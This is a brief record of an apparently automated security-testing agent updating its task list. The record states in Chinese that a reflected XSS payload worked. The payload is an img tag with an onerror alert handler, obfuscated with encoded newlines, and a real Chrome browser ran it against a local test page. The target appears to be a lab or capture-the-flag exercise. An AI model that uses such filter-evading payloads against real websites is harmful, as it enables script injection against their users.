# Action Call Record

## Action

- Name: adjust_todolist
- Human Readable Thought: 

## Params

```json
{"@action":"adjust_todolist","todo_delta":{"close":[{"id":"t3","outcome":"resolved","reason":"证据 xss_executed：真实 Chrome 打开 http://127.0.0.1:33079/page?name=\u003cimg/src=x/onerror=alert('XSS')%20onerror=alert('XSS')%0A//%0A，浏览器返回 dialog.type=alert、message=\"XSS\"，随后已 accept，'XSS' 字符串实际执行。","refs":["xss_executed"]}],"current":"t4"}}
```

